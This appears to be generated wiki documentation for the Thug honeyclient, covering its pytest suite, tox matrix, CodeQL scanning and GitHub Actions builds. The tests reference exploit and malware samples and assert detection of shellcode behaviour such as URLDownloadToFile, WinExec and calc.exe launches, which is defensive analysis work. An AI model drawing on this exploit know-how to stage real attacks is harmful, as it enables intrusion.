A broad set of pylint checks are suppressed because Thug's design (many public methods, many arguments, many branches) does not map well to default pylint limits. The full disabled list is at [pyproject.toml:143-168]().

### ruff

Configured via `[tool.ruff]` at [pyproject.toml:183-185](). The `docs/` directory is excluded.

### pre-commit

`pre-commit run --all-files` is executed as part of every `tox` run [tox.ini:36](). This ensures formatting and static checks are applied consistently across all contributors.

### Coverage

Coverage is configured via `[tool.coverage.run]` [pyproject.toml:178-181](). The only omitted file is `thug/Plugins/IPlugin.py`, which is an interface-only module.

Codecov exclusions are defined in [.codecov.yml]():

| Excluded file | Reason |
|---|---|
| `thug/thug.py` | CLI entry point, impractical to exercise in unit tests |
| `thug/ActiveX/modules/XMLDOMParseError.py` | Rarely reachable path |
| `thug/Analysis/awis/AWIS.py` | Requires live external service |

Sources: [pyproject.toml:136-185](), [.codecov.yml:1-7]()

---

## Development Workflow

**Figure: Local Development Cycle**

```mermaid
flowchart LR
    A["Clone repo\ngit clone"] --> B["Install dev deps\npip install .[test]"]
    B --> C["Install thug config\nsudo cp thug/conf/* /etc/thug/"]
    C --> D["Make changes"]
    D --> E["Run test suite\ntox OR pytest"]
    E --> F{"Tests pass?"}
    F -->|"No"| D
    F -->|"Yes"| G["pre-commit run --all-files"]
    G --> H{"Hooks pass?"}
    H -->|"No"| D
    H -->|"Yes"| I["Open pull request\nagainst master"]
```

Sources: [tox.ini:29-36](), [.github/workflows/linux.yml:44-49]()

### Installing the Thug Configuration

Thug reads its configuration from `/etc/thug/` by default (see page [2.2](#2.2) for the full config path precedence). During development, copy the bundled defaults:

```
sudo mkdir -p /etc/thug/
sudo cp -R thug/conf/* /etc/thug/
```

This step is part of all CI workflows [.github/workflows/linux.yml:46-49](), [.github/workflows/osx.yml:43-45]().

---

## tox Environment Matrix

`tox.ini` defines one environment per supported Python version.

```
envlist = py310, py311, py312, py313, py314
```

[tox.ini:2]()

Each `tox` environment:
1. Upgrades `pip`
2. Installs Thug from source (`pip install .`)
3. Installs test extras (`pip install .[test]`)
4. Verifies the CLI works (`thug --version`)
5. Runs pytest with XML coverage output
6. Runs `pre-commit` on all files

[tox.ini:29-36]()

The `[gh-actions]` section maps GitHub Actions Python version selectors to tox environments [tox.ini:4-11](), so each matrix job runs only its corresponding environment.

Sources: [tox.ini:1-36]()

---

## System-Level Build Dependencies

Some Thug dependencies have native components that must be installed at the OS level before `pip install` will succeed. The table below summarizes what each CI workflow installs.

| Dependency | Linux (apt) | macOS (brew) | Why needed |
|---|---|---|---|
| libemu | built from source | built from source | `pylibemu` shellcode emulation |
| graphviz / libgraphviz-dev | `graphviz libgraphviz-dev` | `graphviz` | `pygraphviz` exploit graphs |
| tesseract-ocr | `tesseract-ocr` | `tesseract` | `pytesseract` OCR |
| libfuzzy-dev | `libfuzzy-dev` | via `ssdeep` | `ssdeep` fuzzy hashing |
| libmagic | (system default) | `libmagic` | `python-magic` content detection |
| unrar | `unrar` | (implicit) | RAR archive extraction |
| fonts | `xfonts-base xfonts-75dpi` | — | `weasyprint` PDF rendering |

[.github/workflows/linux.yml:26-28](), [.github/workflows/osx.yml:26-28]()

libemu must be built from source on both platforms:

```
git clone https://github.com/buffer/libemu.git
cd libemu && autoreconf -v -i && ./configure && sudo make install
```

[.github/workflows/linux.yml:31-38]()

---

## Security Scanning

CodeQL runs on every push and pull request to `master`, and on a weekly schedule (every Wednesday at midnight UTC) [.github/workflows/codeql.yml:8-12]().

It analyzes both `python` and `javascript` language targets [.github/workflows/codeql.yml:29-30](). This covers the Python source code and the JavaScript files embedded in the Thug package (e.g., `thug.js`, `atob.js`, hook scripts).

Sources: [.github/workflows/codeql.yml:1-71]()

---

# Page: Testing

# Testing

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/Analysis/test_Honeyagent.py](tests/Analysis/test_Honeyagent.py)
- [tests/DOM/test_HTTPSession.py](tests/DOM/test_HTTPSession.py)
- [tests/DOM/test_JSInspector.py](tests/DOM/test_JSInspector.py)
- [tests/DOM/test_Location.py](tests/DOM/test_Location.py)
- [tests/DOM/test_MimeTypes.py](tests/DOM/test_MimeTypes.py)
- [tests/DOM/test_Personality.py](tests/DOM/test_Personality.py)
- [tests/DOM/test_SchemeHandler.py](tests/DOM/test_SchemeHandler.py)
- [tests/Encoding/test_Encoding.py](tests/Encoding/test_Encoding.py)
- [tests/Logging/modules/__init__.py](tests/Logging/modules/__init__.py)
- [tests/Logging/modules/test_ElasticSearch.py](tests/Logging/modules/test_ElasticSearch.py)
- [tests/Logging/modules/test_JSON.py](tests/Logging/modules/test_JSON.py)
- [tests/Logging/modules/test_MongoDB.py](tests/Logging/modules/test_MongoDB.py)
- [tests/Logging/test_BaseLogging.py](tests/Logging/test_BaseLogging.py)
- [tests/Logging/test_ThugLogging.py](tests/Logging/test_ThugLogging.py)
- [tests/ThugAPI/test_ThugOpts.py](tests/ThugAPI/test_ThugOpts.py)
- [tests/ThugAPI/test_Watchdog.py](tests/ThugAPI/test_Watchdog.py)
- [tests/functional/test_classifiers.py](tests/functional/test_classifiers.py)
- [tests/functional/test_exploits.py](tests/functional/test_exploits.py)
- [tests/functional/test_misc_chrome.py](tests/functional/test_misc_chrome.py)
- [tests/functional/test_misc_firefox.py](tests/functional/test_misc_firefox.py)
- [tests/functional/test_misc_ie100.py](tests/functional/test_misc_ie100.py)
- [tests/functional/test_misc_ie110.py](tests/functional/test_misc_ie110.py)
- [tests/functional/test_misc_ie60.py](tests/functional/test_misc_ie60.py)
- [tests/functional/test_misc_ie70.py](tests/functional/test_misc_ie70.py)
- [tests/functional/test_misc_ie90.py](tests/functional/test_misc_ie90.py)
- [tests/functional/test_misc_safari.py](tests/functional/test_misc_safari.py)
- [tests/functional/test_webtracking.py](tests/functional/test_webtracking.py)
- [tests/samples/exploits/mimikatz.js](tests/samples/exploits/mimikatz.js)
- [tests/samples/exploits/qakbot.html](tests/samples/exploits/qakbot.html)
- [tests/samples/misc/testHTMLAudioElement.html](tests/samples/misc/testHTMLAudioElement.html)
- [thug/ActiveX/modules/System/Runtime/Serialization/Formatters/Binary/BinaryFormatter.py](thug/ActiveX/modules/System/Runtime/Serialization/Formatters/Binary/BinaryFormatter.py)
- [thug/ActiveX/modules/System/Security/Cryptography/FromBase64Transform.py](thug/ActiveX/modules/System/Security/Cryptography/FromBase64Transform.py)
- [thug/ActiveX/modules/System/Security/Cryptography/__init__.py](thug/ActiveX/modules/System/Security/Cryptography/__init__.py)
- [thug/ActiveX/modules/System/Security/__init__.py](thug/ActiveX/modules/System/Security/__init__.py)
- [thug/ActiveX/modules/System/Text/ASCIIEncoding.py](thug/ActiveX/modules/System/Text/ASCIIEncoding.py)
- [thug/ActiveX/modules/System/Text/__init__.py](thug/ActiveX/modules/System/Text/__init__.py)
- [thug/DOM/JScriptEncode.py](thug/DOM/JScriptEncode.py)
- [thug/DOM/Location.py](thug/DOM/Location.py)
- [thug/Encoding/Encoding.py](thug/Encoding/Encoding.py)
- [tox.ini](tox.ini)

</details>



This page documents the Thug test suite: its directory layout, the functional test classes organized by browser personality, the `do_perform_test` helper pattern that all functional tests share, the exploit and logging unit tests, and how to run the suite with `pytest` and `tox`. For information about the CI environments that execute these tests automatically, see [10.2](#10.2).

---

## Overview

Thug's tests are split into two broad categories:

- **Functional tests** — run the full analysis pipeline against local HTML/JS sample files and assert that specific log messages were emitted.
- **Unit tests** — directly instantiate individual classes (`MongoDB`, `ThugLogging`, `ThugOpts`, etc.) and verify their behavior in isolation.

All tests use [pytest](https://pytest.org) and are discovered automatically from the `tests/` directory tree. Coverage is collected via `pytest-cov`.

---

## Directory Layout

```
tests/
├── functional/
│   ├── test_misc_ie60.py
│   ├── test_misc_ie70.py
│   ├── test_misc_ie90.py
│   ├── test_misc_ie100.py
│   ├── test_misc_ie110.py
│   ├── test_misc_chrome.py
│   ├── test_misc_firefox.py
│   ├── test_misc_safari.py
│   ├── test_exploits.py
│   ├── test_classifiers.py
│   └── test_webtracking.py
├── Logging/
│   ├── test_ThugLogging.py
│   ├── test_BaseLogging.py
│   └── modules/
│       ├── test_MongoDB.py
│       ├── test_ElasticSearch.py
│       └── test_JSON.py
├── DOM/
│   ├── test_Location.py
│   ├── test_HTTPSession.py
│   ├── test_Personality.py
│   └── test_SchemeHandler.py
├── ThugAPI/
│   ├── test_ThugOpts.py
│   └── test_Watchdog.py
├── Analysis/
│   └── test_Honeyagent.py
├── Encoding/
│   └── test_Encoding.py
├── samples/
│   ├── misc/          (HTML/JS samples for functional tests)
│   ├── exploits/      (exploit HTML samples)
│   └── classifiers/   (YARA classifier samples)
└── signatures/        (YARA rule files used by classifier tests)
```

Sources: [tox.ini:1-36](), [tests/functional/test_misc_ie90.py:1-43](), [tests/Logging/modules/test_MongoDB.py:1-30]()

---

## Functional Test Classes by Browser Personality

Each functional test file defines one test class. The class configures a specific browser personality through `ThugAPI` before running each sample. The table below maps file to class name and the personality string passed to `set_useragent`.

| File | Class | Personality String |
|---|---|---|
| `tests/functional/test_misc_ie60.py` | `TestMiscSamplesIE` | `winxpie60` |
| `tests/functional/test_misc_ie70.py` | `TestMiscSamplesIE` | `winxpie70` |
| `tests/functional/test_misc_ie90.py` | `TestMiscSamplesIE` | `win7ie90` |
| `tests/functional/test_misc_ie100.py` | `TestMiscSamplesIE` | `win7ie100` |
| `tests/functional/test_misc_ie110.py` | `TestMiscSamplesIE` | `win10ie110` |
| `tests/functional/test_misc_chrome.py` | `TestMiscSamplesChrome` | `win7chrome49` |
| `tests/functional/test_misc_firefox.py` | `TestMiscSamplesFirefox` | `linuxfirefox40` |
| `tests/functional/test_misc_safari.py` | `TestMiscSamplesSafari` | `osx10safari5` |
| `tests/functional/test_exploits.py` | `TestExploitSamples` | `win7ie90` (default) |
| `tests/functional/test_classifiers.py` | `TestClassifiers` | `winxpie70` / `win7ie90` |
| `tests/functional/test_webtracking.py` | `TestWebTracking` | `win7ie90` |

Some test methods accept a `useragent` keyword argument to override the default for a specific case (e.g., `test_test5` in `TestMiscSamplesFirefox` passes `win7firefox3`).

Sources: [tests/functional/test_misc_ie60.py:9-34](), [tests/functional/test_misc_ie70.py:9-34](), [tests/functional/test_misc_ie90.py:9-43](), [tests/functional/test_misc_ie100.py:9-35](), [tests/functional/test_misc_ie110.py:9-35](), [tests/functional/test_misc_chrome.py:9-34](), [tests/functional/test_misc_firefox.py:9-35](), [tests/functional/test_misc_safari.py:9-34](), [tests/functional/test_exploits.py:9-34]()

---

## The `do_perform_test` Helper Pattern

Every functional test class defines a `do_perform_test` method that encapsulates the full analysis cycle. All individual `test_*` methods delegate to it. The pattern is uniform across all browser personality files.

**Functional Test Execution Flow**

```mermaid
flowchart TD
    TM["test_* method"]
    DPT["do_perform_test(caplog, sample, expected)"]
    TAPI["ThugAPI()"]
    CFG["set_useragent / set_events\nset_connect_timeout / set_ssl_verify\nset_features_logging / disable_cert_logging"]
    INIT["log_init(sample)"]
    RUN["run_local(sample)"]
    RECORDS["caplog.records → [r.message ...]"]
    MATCH["count substring matches\nexpected ⊆ records"]
    ASSERT["assert matches >= len(expected)"]

    TM --> DPT
    DPT --> TAPI
    TAPI --> CFG
    CFG --> INIT
    INIT --> RUN
    RUN --> RECORDS
    RECORDS --> MATCH
    MATCH --> ASSERT
```

Sources: [tests/functional/test_misc_ie90.py:13-42](), [tests/functional/test_misc_ie60.py:13-34](), [tests/functional/test_exploits.py:13-34]()

### Key details

- **`caplog`** is a built-in pytest fixture that captures log records emitted to the `"Thug"` logger during the test.
- **Matching logic**: the assertion is `matches >= len(expected)`, meaning every string in `expected` must appear as a substring of at least one captured log message. Multiple expected strings can match the same record.
- **`set_connect_timeout(2)`** is set in all tests to prevent real network connections from blocking the test suite for long.
- **`nofetch` variant** (IE 9.0 only): some tests call `thug.set_no_fetch()` to assert that redirect logging occurs even when fetching is disabled — see `test_testLocation1_nofetch` in [tests/functional/test_misc_ie90.py:202-207]().

### Options set per-personality

Different test classes enable different logging modes to exercise more of the pipeline:

| Personality File | Extra Options |
|---|---|
| `test_misc_ie90.py` | `set_json_logging` (in exploit helper), `set_no_fetch` (optional) |
| `test_misc_ie100.py` | `set_file_logging` |
| `test_misc_ie110.py` | `set_file_logging` |
| `test_exploits.py` | `set_json_logging`, `set_features_logging` |
| `test_classifiers.py` | `add_htmlclassifier`, `add_jsclassifier`, `add_urlclassifier`, etc. |
| `test_webtracking.py` | `set_web_tracking`, `enable_cert_logging`, `set_log_verbose` |

Sources: [tests/functional/test_misc_ie100.py:13-35](), [tests/functional/test_misc_ie110.py:13-35](), [tests/functional/test_exploits.py:13-34](), [tests/functional/test_classifiers.py:51-104](), [tests/functional/test_webtracking.py:13-37]()

---

## Functional Test Categories

### Miscellaneous DOM Tests (`tests/samples/misc/`)

These test W3C DOM compliance and browser-specific behavior. The same HTML samples are run under all browser personalities so that personality-specific output differences are verified. Common categories:

| Sample Pattern | What Is Verified |
|---|---|
| `test1.html` – `test5.html` | Basic JS execution, `alert()` output |
| `testAppendChild.html` | `appendChild`, error messages for invalid inputs |
| `testLocation*.html` | `document.location` redirect logging |
| `testMicrosoftXMLHTTPEvent*.html` | ActiveX `XMLHTTP` open/send, shellcode detection |
| `testLocalStorage.html` / `testSessionStorage.html` | Web Storage API |
| `testCCInterpreter.html` | IE conditional compilation — version varies by personality |
| `PluginDetect-0.7.6.html` / `PluginDetect-0.7.8.html` | Plugin version detection via `navigator` |

The `testCCInterpreter` expected output is personality-specific:

| Personality | Expected JS Version String |
|---|---|
| `winxpie60` | `JavaScript version: 5.6` |
| `winxpie70` | `JavaScript version: 5.7` |
| `win7ie90` | `JavaScript version: 9` |
| `win7ie100` | `JavaScript version: 10` |
| `win10ie110` | `JavaScript version: 11` |

Sources: [tests/functional/test_misc_ie60.py:263-269](), [tests/functional/test_misc_ie70.py:253-259](), [tests/functional/test_misc_ie90.py:464-467](), [tests/functional/test_misc_ie100.py:294-300](), [tests/functional/test_misc_ie110.py:268-274]()

### Exploit Tests (`tests/functional/test_exploits.py`)

`TestExploitSamples` tests HTML files in `tests/samples/exploits/` that exercise the ActiveX exploit emulation layer. Each test asserts that specific ActiveX warning messages, shellcode API names (`WinExec`, `URLDownloadToFile`, `LoadLibraryA`, `ExitProcess`), or redirect log entries appear in the output.

Examples:

- `test_22196` — expects `[NCTAudioFile2 ActiveX] Overflow in SetFormatLikeSample`, `WinExec`, `calc.exe`
- `test_GLIEDown2` — expects shellcode API trace: `LoadLibraryA`, `URLDownloadToFile`, URL, `WinExec`
- `test_MSVFP` — expects `[Microsoft VFP_OLE_Server ActiveX] Trying to run: calc.exe`

The exploit test helper also accepts a `useragent` parameter to run the same exploit under a different personality.

Sources: [tests/functional/test_exploits.py:9-45](), [tests/functional/test_exploits.py:584-593](), [tests/functional/test_exploits.py:697-701]()

### Classifier Tests (`tests/functional/test_classifiers.py`)

`TestClassifiers` tests the YARA classification and custom classifier callback system. The `do_perform_test` method calls:

- `reset_customclassifiers()` and `add_customclassifier(type, callback)` to register a `catchall` function per content type.
- `add_htmlclassifier`, `add_jsclassifier`, `add_urlclassifier`, `add_urlfilter`, `add_textclassifier`, `add_vbsclassifier` with YARA rule files from `tests/signatures/`.

Assertions verify that classifier match log lines appear, e.g. `[HTML Classifier]` followed by the rule name and classification label.

Sources: [tests/functional/test_classifiers.py:9-113]()

### Web Tracking Tests (`tests/functional/test_webtracking.py`)

`TestWebTracking` enables `set_web_tracking()` and checks for `[TRACKING]` log prefixes emitted by the `WebTracking` module when `localStorage`/`sessionStorage` operations and cookie attributes are observed.

Sources: [tests/functional/test_webtracking.py:9-58]()

---

## Unit Tests

### Logging Module Tests

**Test class and file mapping**

```mermaid
flowchart LR
    subgraph "tests/Logging/"
        TL["test_ThugLogging.py\nTestThugLogging"]
        BL["test_BaseLogging.py\nTestBaseLogging"]
        subgraph "modules/"
            MDB["test_MongoDB.py\nTestMongoDB"]
            ES["test_ElasticSearch.py\nTestElasticSearch"]
            JS["test_JSON.py\nTestJSON"]
        end
    end

    subgraph "thug/Logging/"
        ThugLogging["ThugLogging"]
        BaseLogging["BaseLogging"]
        MongoDB["MongoDB"]
        ElasticSearch["ElasticSearch"]
        JSON["JSON"]
    end

    TL --> ThugLogging
    BL --> BaseLogging
    MDB --> MongoDB
    ES --> ElasticSearch
    JS --> JSON
```

Sources: [tests/Logging/test_ThugLogging.py:1-50](), [tests/Logging/test_BaseLogging.py:1-30](), [tests/Logging/modules/test_MongoDB.py:1-50](), [tests/Logging/modules/test_ElasticSearch.py:1-50](), [tests/Logging/modules/test_JSON.py:1-50]()

#### `TestMongoDB` (`tests/Logging/modules/test_MongoDB.py`)

Most methods in `TestMongoDB` are gated with:

```python
@pytest.mark.skipif(
    not (IN_GITHUB_ACTIONS), reason="Test works just in Github Actions (Linux)"
)
```

where `IN_GITHUB_ACTIONS` is `True` only when `GITHUB_ACTIONS=true` and `RUNNER_OS=Linux`. This means MongoDB tests only run in the Linux CI environment where a real MongoDB instance is available as a service.

Key tests:

| Test Method | What It Verifies |
|---|---|
| `test_address` | Invalid connection URI disables the module |
| `test_init` | Default init without address disables the module |
| `test_make_counter` | Counter generator increments correctly |
| `test_get_url` | URL deduplication in `urls` collection |
| `test_set_url` | Analysis document creation |
| `test_log_connection` | Connection document + exploit graph node insertion |
| `test_log_exploit_event` | Exploit document creation |
| `test_log_image_ocr` | Image OCR document creation |

Sources: [tests/Logging/modules/test_MongoDB.py:63-200]()

#### `TestElasticSearch` (`tests/Logging/modules/test_ElasticSearch.py`)

ElasticSearch tests use `mock.patch` to avoid requiring a live ES instance. The `test_ping_error` test patches `elasticsearch.Elasticsearch` and verifies the warning log when `ping()` returns `False`. Most live-connection tests are currently disabled with `IN_GITHUB_ACTIONS` to skip them.

Sources: [tests/Logging/modules/test_ElasticSearch.py:38-114]()

#### `TestThugLogging` (`tests/Logging/test_ThugLogging.py`)

Tests key `ThugLogging` methods including `set_url`, `add_code_snippet`, `log_file`, `log_event`, `log_connection`, and `log_exploit_event` directly, without running a full analysis.

Sources: [tests/Logging/test_ThugLogging.py:26-100]()

### DOM Unit Tests

| File | Class | What Is Tested |
|---|---|---|
| `tests/DOM/test_Location.py` | `TestLocation` | `Location` property getters/setters, redirect behavior |
| `tests/DOM/test_HTTPSession.py` | — | `HTTPSession` initialization |
| `tests/DOM/test_Personality.py` | — | `Personality` profile loading |
| `tests/DOM/test_SchemeHandler.py` | — | `SchemeHandler` dispatch |

These tests construct the logger-side environment manually by setting attributes on the `log` object directly (e.g., `log.ThugOpts = ThugOpts()`, `log.HTTPSession = HTTPSession()`), rather than going through `ThugAPI`.

Sources: [tests/DOM/test_Location.py:1-53]()

### ThugAPI Unit Tests

| File | Class | What Is Tested |
|---|---|---|
| `tests/ThugAPI/test_ThugOpts.py` | `TestThugOpts` | All `ThugOpts` property setters and getters |
| `tests/ThugAPI/test_Watchdog.py` | `TestWatchDog` | Timeout and abort signaling logic |

Sources: [tests/ThugAPI/test_ThugOpts.py:14-40](), [tests/ThugAPI/test_Watchdog.py:28-43]()

---

## Test Infrastructure Setup Pattern

Unit tests that need the full logging/network stack set it up by directly assigning to the `log` object. This mirrors how `ThugAPI.__init__` configures the global logger.

**Unit Test Logger Initialization Pattern**

```mermaid
flowchart TD
    subgraph "Module-level setup (e.g. test_MongoDB.py)"
        LOG["log = logging.getLogger('Thug')"]
        TOPTS["log.ThugOpts = ThugOpts()"]
        HSESS["log.HTTPSession = HTTPSession()"]
        TLOG["log.ThugLogging = ThugLogging()"]
        TVULN["log.ThugVulnModules = ThugVulnModules()"]
        ENC["log.Encoding = Encoding()"]
        HOOKS["log.PyHooks = dict()"]
    end

    LOG --> TOPTS --> HSESS --> TLOG --> TVULN --> ENC --> HOOKS
```

Sources: [tests/Logging/modules/test_MongoDB.py:15-27](), [tests/Logging/modules/test_JSON.py:17-26](), [tests/DOM/test_Location.py:20-31]()

---

## Running the Tests

### With pytest directly

```
pytest --cov-report xml
```

Coverage output is written to `coverage.xml`.

### With tox

```
tox
```

`tox.ini` defines the environment matrix and pre-test setup:

```
[tox]
envlist = py310, py311, py312, py313, py314

[testenv]
commands_pre =
    pip install --upgrade pip
    pip install .
    pip install .[test]
commands =
    thug --version
    pytest --cov-report xml
    pre-commit run --all-files
```

The `thug --version` step verifies the package installed correctly before running tests. `pre-commit run --all-files` runs linting and formatting checks as part of the same tox invocation.

Sources: [tox.ini:1-36]()

### Environment variables

The following environment variables are forwarded into tox environments and control test behavior:

| Variable | Effect |
|---|---|
| `GITHUB_ACTIONS` | Enables MongoDB/ES tests when `true` |
| `RUNNER_OS` | Further gates MongoDB tests to `Linux` only |
| `TOXENV` | Passed through for CI introspection |

Sources: [tox.ini:13-20](), [tests/Logging/modules/test_MongoDB.py:29-31]()

---

## Test Coverage and Exclusions

- The `# pragma: no cover` comment appears on methods that cannot be tested without a live network connection. For example, `Location.toString` in [thug/DOM/Location.py:34]() is marked this way.
- MongoDB and ElasticSearch tests that require live service connections are gated with `@pytest.mark.skipif` and only run in the Linux GitHub Actions environment.
- The `BUILD_LIB = 1` environment variable set in `tox.ini` instructs the package build to compile native extensions where applicable.

Sources: [tox.ini:23-23](), [thug/DOM/Location.py:34-35](), [tests/Logging/modules/test_MongoDB.py:63-66]()

---

# Page: CI/CD and Build System

# CI/CD and Build System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.codecov.yml](.codecov.yml)
- [.github/workflows/codeql.yml](.github/workflows/codeql.yml)
- [.github/workflows/linux.yml](.github/workflows/linux.yml)
- [.github/workflows/osx.yml](.github/workflows/osx.yml)
- [docs/source/build.rst](docs/source/build.rst)
- [pyproject.toml](pyproject.toml)
- [tests/functional/test_asyncprefetch.py](tests/functional/test_asyncprefetch.py)
- [thug/Logging/modules/ExploitGraph.py](thug/Logging/modules/ExploitGraph.py)
- [tools/distributed/requirements.txt](tools/distributed/requirements.txt)
- [tox.ini](tox.ini)
- [utils/requirements.txt](utils/requirements.txt)

</details>



This page documents the build configuration, automated test pipeline, and continuous integration workflows for the Thug project. It covers `pyproject.toml` (build backend and dependency declarations), `tox.ini` (test environment matrix), the three GitHub Actions workflows (Linux, macOS, and CodeQL), and Codecov coverage reporting. For information about the test suite itself — test file organization, helper patterns, and how to write tests — see [Testing](#10.1).

---

## Build Backend

Thug uses `setuptools` as its build backend, declared in [pyproject.toml:1-7]().

| Key | Value |
|-----|-------|
| Build backend | `setuptools.build_meta` |
| Backend requirements | `setuptools>=65.5.1`, `appdirs`, `wheel` |
| Minimum Python | `>=3.10` |
| Supported platforms | `linux`, `darwin` |
| Version source | `thug.__version__` (dynamic) |
| Entry point | `thug = "thug.thug:main"` |

The `version` field is declared dynamic and resolved at build time from the `thug.__version__` attribute [pyproject.toml:133-134]().

The `[tool.setuptools.packages.find]` stanza excludes non-package directories (`build*`, `docker*`, `docs*`, `tests*`, `tools*`, `utils*`) from the built distribution [pyproject.toml:116-124]().

Sources: [pyproject.toml:1-134]()

---

## Dependency Groups

Dependencies are split into a core set and four optional extras.

### Core Dependencies

[pyproject.toml:39-64]()

| Package | Version | Purpose |
|---------|---------|---------|
| `stpyv8` | 13.1.201.22 | V8 JavaScript engine wrapper |
| `beautifulsoup4` | 4.14.3 | HTML parsing |
| `lxml` | 6.0.2 | XML/HTML processing |
| `pymongo` | 4.16.0 | MongoDB logging backend |
| `yara-python` | 4.5.4 | YARA classification rules |
| `pylibemu` | 1.0 | Shellcode emulation (libemu binding) |
| `requests` | 2.32.5 | HTTP session layer |
| `requests-futures` | 1.0.2 | Async prefetch support |
| `pysocks` | 1.7.1 | SOCKS proxy support |
| `ssdeep` | 3.4 | Fuzzy hashing of samples |
| `dhash` | 1.4 | Favicon perceptual hashing |
| `networkx` | 3.4.2 (py310) / 3.6.1 (>py310) | Exploit graph construction |
| `zope.interface` | 8.2 | Interface/ABC mechanism |
| `python-magic` | 0.4.27 | MIME type detection |
| `pefile` | 2024.8.26 | PE file analysis |
| `pillow` | 12.1.0 | Image processing |
| `rarfile` | 4.2 | RAR archive handling |

Note the Python-version-conditional `networkx` pin [pyproject.toml:47-48]().

### Optional Extras

[pyproject.toml:72-105]()

| Extra | Packages | Enables |
|-------|---------|---------|
| `elasticsearch` | `elasticsearch` | ElasticSearch logging backend |
| `exploitgraph` | `pygraphviz` | Exploit graph image rendering |
| `image` | `pytesseract`, `weasyprint` | Screenshot generation and OCR |
| `shellcode` | `speakeasy-emulator` | Windows shellcode emulation via speakeasy |
| `documentation` | `sphinx`, `python-docs-theme` | Sphinx doc builds |
| `test` | all of `elasticsearch`, `exploitgraph`, `image` + `mock`, `pytest`, `pytest-cov`, `pytest-timeout`, `pre-commit`, `safety`, `tox` | Full test environment |

The `test` extra pulls in the three feature extras automatically via `thug[elasticsearch,exploitgraph,image]` [pyproject.toml:96]().

Sources: [pyproject.toml:39-105]()

---

## Tox Environment Matrix

`tox.ini` defines the test environment matrix and maps GitHub Actions Python versions to tox environment names.

[tox.ini:1-36]()

**Diagram: tox environment matrix**

```mermaid
graph LR
    subgraph "tox.ini envlist"
        py310["py310"]
        py311["py311"]
        py312["py312"]
        py313["py313"]
        py314["py314"]
    end

    subgraph "gh-actions mapping"
        p310["Python 3.10"] --> py310
        p311["Python 3.11"] --> py311
        p312["Python 3.12"] --> py312
        p313["Python 3.13"] --> py313
        p314["Python 3.14"] --> py314
    end

    subgraph "testenv commands"
        cmd1["pip install --upgrade pip"]
        cmd2["pip install ."]
        cmd3["pip install .[test]"]
        cmd4["thug --version"]
        cmd5["pytest --cov-report xml"]
        cmd6["pre-commit run --all-files"]
    end

    py310 --> cmd1
    py311 --> cmd1
    py312 --> cmd1
    py313 --> cmd1
    py314 --> cmd1
    cmd1 --> cmd2 --> cmd3 --> cmd4 --> cmd5 --> cmd6
```

### Environment Variables Passed Through

The `passenv` block in `[testenv]` [tox.ini:13-21]() forwards these to the test process:

| Variable Group | Variables |
|---------------|-----------|
| Tox self | `TOXENV` |
| GitHub Actions | `CI`, `GITHUB_*`, `RUNNER_*` |
| Travis (legacy) | `TRAVIS`, `TRAVIS_*` |
| Safety | `SAFETY_*` |

`BUILD_LIB=1` is set unconditionally via `setenv` [tox.ini:23-24](), which is required for the `ssdeep` C extension build.

The `allowlist_externals` permits `sudo`, `mkdir`, `wget`, and `unzip` [tox.ini:25-28](), enabling system-level setup steps that tests may invoke.

Sources: [tox.ini:1-36]()

---

## GitHub Actions Workflows

Three workflow files live in `.github/workflows/`.

| File | Trigger | Runner | Purpose |
|------|---------|--------|---------|
| `linux.yml` | push, pull_request | `ubuntu-22.04` | Full test run with MongoDB + ElasticSearch services |
| `osx.yml` | push, pull_request | `macos-14` | Full test run without service containers |
| `codeql.yml` | push/PR to `master`, weekly cron | `ubuntu-latest` | Static security analysis |

---

### Linux Workflow

[.github/workflows/linux.yml:1-76]()

Runs on `ubuntu-22.04` for Python versions `3.10`, `3.11`, `3.12`, `3.13`, `3.14` using `fail-fast: false` so a failure in one version does not cancel others.

**Diagram: Linux CI step sequence**

```mermaid
flowchart TD
    S1["STEP 1: actions/checkout@v4"]
    S2["STEP 2: actions/setup-python@v5\n(matrix.python-version)"]
    S3["STEP 3: apt-get install\nlibfuzzy-dev graphviz tesseract-ocr unrar xfonts-*"]
    S4["STEP 4: clone buffer/libemu\nautoreconf + configure + make install\nsudo ldconfig"]
    S5["STEP 5: pip install tox tox-gh-actions appdirs"]
    S6["STEP 6: mkdir /etc/thug/\ncp thug/conf/* /etc/thug/"]
    S7["STEP 7: sysctl tuning\nvm.swappiness vm.max_map_count fs.file-max"]
    S8["STEP 8: elastic/elastic-github-actions\nelasticsearch 8.11.0 (security-enabled: false)"]
    S9["STEP 9: DigiPie/mongo-action@v2.0.1"]
    S10["STEP 10: tox"]
    S11["STEP 11: codecov/codecov-action@v4\n(CODECOV_TOKEN secret)"]

    S1 --> S2 --> S3 --> S4 --> S5 --> S6 --> S7 --> S8 --> S9 --> S10 --> S11
```

Notable details:

- **libemu** is compiled from source from `https://github.com/buffer/libemu.git` since it is not in the Ubuntu package registry [.github/workflows/linux.yml:31-38]().
- **Thug configuration** is installed to `/etc/thug/` by copying from `thug/conf/` [.github/workflows/linux.yml:46-49]().
- **ElasticSearch 8.11.0** is started as a service with security disabled [.github/workflows/linux.yml:58-62]().
- **MongoDB** is started using the `DigiPie/mongo-action@v2.0.1` action [.github/workflows/linux.yml:64-65]().
- **Coverage** is uploaded to Codecov using `fail_ci_if_error: true`, so a failed upload breaks the build [.github/workflows/linux.yml:71-75]().

Sources: [.github/workflows/linux.yml:1-76]()

---

### macOS Workflow

[.github/workflows/osx.yml:1-55]()

Runs on `macos-14` for the same five Python versions. GitHub Actions service containers are not available on macOS runners, so no MongoDB or ElasticSearch services are started. Coverage upload is also omitted from this workflow.

**Diagram: macOS CI step sequence**

```mermaid
flowchart TD
    M1["actions/checkout@v4"]
    M2["actions/setup-python@v5"]
    M3["brew install:\nautoconf libtool automake\ngraphviz tesseract libmagic"]
    M4["ln -s glibtoolize → libtoolize\npip install tox tox-gh-actions appdirs\nBUILD_LIB=1 pip install ssdeep\npip install pygraphviz (with graphviz prefix flags)"]
    M5["clone buffer/libemu\nautoreconf + configure + make install"]
    M6["sudo mkdir /etc/thug/\ncp thug/conf/* /etc/thug/"]
    M7["symlink dylibs:\nlibgobject libpango libharfbuzz\nlibfontconfig libpangoft2"]
    M8["tox"]

    M1 --> M2 --> M3 --> M4 --> M5 --> M6 --> M7 --> M8
```

Notable macOS-specific steps:

- `pygraphviz` requires explicit include/library paths pointing to the Homebrew-installed graphviz prefix [.github/workflows/osx.yml:31]().
